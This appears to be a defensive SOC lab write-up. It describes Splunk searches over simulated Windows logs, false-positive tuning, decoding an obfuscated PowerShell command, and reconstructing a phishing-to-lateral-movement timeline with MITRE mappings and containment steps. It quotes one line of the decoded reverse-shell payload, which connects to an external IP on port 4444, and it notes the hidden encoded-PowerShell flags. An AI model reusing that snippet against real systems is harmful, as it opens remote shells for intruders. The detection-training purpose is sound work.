# 04 - SIEM Log Analysis, False-Positive Tuning & Event Correlation (Splunk SPL)

## 📌 Objective & Scenario
Ingested and investigated Windows endpoint process creation (`Event ID 4688`) and authentication (`Event ID 4625`) logs in **Splunk Enterprise** from a simulated corporate workstation (`WIN11-FIN-04`). The goal of this lab was to filter out routine administrative noise (false positives), isolate anomalous PowerShell execution, decode an obfuscated payload, and correlate follow-on post-exploitation events across the attack lifecycle.

---

## 🛠️ Tools & Environment
* **SIEM Platform:** Splunk Enterprise (SPL)
* **Payload Deobfuscation:** CyberChef (Base64 & UTF-16LE decoding)
* **Telemetry Dataset:** Windows Security & Process Creation Logs (`windows_endpoint_logs.csv`)

---

## 🔍 Investigation Walkthrough

### 1. Log Ingestion & Field Verification
Uploaded the Windows endpoint telemetry CSV into Splunk (`index="main"`) and verified field extraction across `timestamp`, `user`, `event_id`, `parent_process`, `process_name`, `command_line`, `dest_ip`, and `dest_port`.

![Splunk Data Ingestion](screenshots/01-splunk-ingestion.png)

---

### 2. Broad Baseline Hunt (High Alert Noise)
Executed an initial broad search to identify all `powershell.exe` activity on the workstation:

```spl
index="main" process_name="powershell.exe"
| table timestamp, user, parent_process, command_line, dest_ip, dest_port
```

**Analyst Note:** The baseline query returned **4 events**. Reviewing parent-child process relationships and file paths confirmed that **3 of the 4 events (75%)** were benign, scheduled IT administrative scripts (`health_check.ps1`, `Get-WindowsUpdateLog`, and `backup_sync.ps1`) running under the `SYSTEM` account.

![Baseline PowerShell Query](screenshots/02-baseline-powershell.png)

---

### 3. False-Positive Tuning
To eliminate administrative alert fatigue and isolate true threats, refined the SPL query to exclude `SYSTEM` context activity and verified internal IT script directories (`C:\ProgramData\IT_Admin\`):

```spl
index="main" process_name="powershell.exe" user!="SYSTEM" NOT command_line="*\\IT_Admin\\*"
| table timestamp, user, parent_process, command_line, dest_ip, dest_port
```

**Finding:** Filtering out routine baseline noise reduced results by 75% and isolated **1 high-fidelity alert** at `09:14:11Z` under user `m.santos`. In this event, Microsoft Word (`WINWORD.EXE`) spawned a hidden, Base64-encoded PowerShell command (`-nop -w hidden -enc`) initiating an outbound connection to `185.220.101.45` over TCP port `4444`.

![Tuned PowerShell Alert](screenshots/03-tuned-powershell-alert.png)

---

### 4. Payload Deobfuscation (CyberChef)
Extracted the Base64 string from the suspicious command line and decoded it in **CyberChef** (`From Base64` -> `Decode text: UTF-16LE`), confirming a PowerShell TCP reverse-shell script connecting to `185.220.101.45:4444`:

```powershell
$client = New-Object System.Net.Sockets.TCPClient('185.220.101.45',4444)
```

![CyberChef Decoded Payload](screenshots/05-cyberchef-decoded-payload.png)

---

### 5. Chronological Event Correlation (Attack Chain Reconstruction)
Pivoted on host `WIN11-FIN-04` and user `m.santos` to correlate surrounding log entries and reconstruct the full sequence of attacker activity:

```spl
index="main" host="WIN11-FIN-04" user="m.santos"
| sort timestamp
| table timestamp, event_id, parent_process, process_name, command_line, dest_ip, dest_port, status
```

![Correlated Attack Timeline](screenshots/04-correlated-timeline.png)

| Timestamp (UTC) | Event / Process | Observed Activity | MITRE ATT&CK Mapping |
| :--- | :--- | :--- | :--- |
| `09:14:05Z` | `WINWORD.EXE` | User opened macro-enabled email attachment `Invoice_Q4_Urgent.docm` via Outlook | **T1566.001** (Spearphishing Attachment) |
| `09:14:11Z` | `powershell.exe` | Word spawned hidden encoded PowerShell connecting to `185.220.101.45:4444` | **T1059.001** (PowerShell) / **T1071** (C2) |
| `09:14:18Z` | `whoami.exe` | Executed `whoami /all` to enumerate local user privileges | **T1033** (System Owner/User Discovery) |
| `09:14:25Z` | `net.exe` | Queried `Domain Admins` group membership over LDAP (`port 389`) | **T1087.002** (Domain Account Discovery) |
| `09:15:10Z` | `Event ID 4625` | Multiple failed SMB authentication attempts (`Logon Type 3`) to `WIN11-HR-02` (`10.10.2.19`) | **T1021.002** (SMB/Windows Admin Shares) |

---

## 🛡️ Containment & Detection Recommendations
1. **Host Isolation:** Immediately isolate `WIN11-FIN-04` from the corporate network to sever the active C2 session and prevent lateral movement.
2. **Account & Session Reset:** Revoke active authentication tokens and force a password reset for user `m.santos`.
3. **Network Blocking:** Block outbound traffic to malicious IP `185.220.101.45` and restrict non-standard outbound ports (such as TCP `4444`) at the perimeter firewall.
4. **SIEM Rule Engineering:** Implement a high-priority detection rule alerting whenever Microsoft Office processes (`WINWORD.EXE`, `EXCEL.EXE`) spawn command-line interpreters (`powershell.exe`, `cmd.exe`).
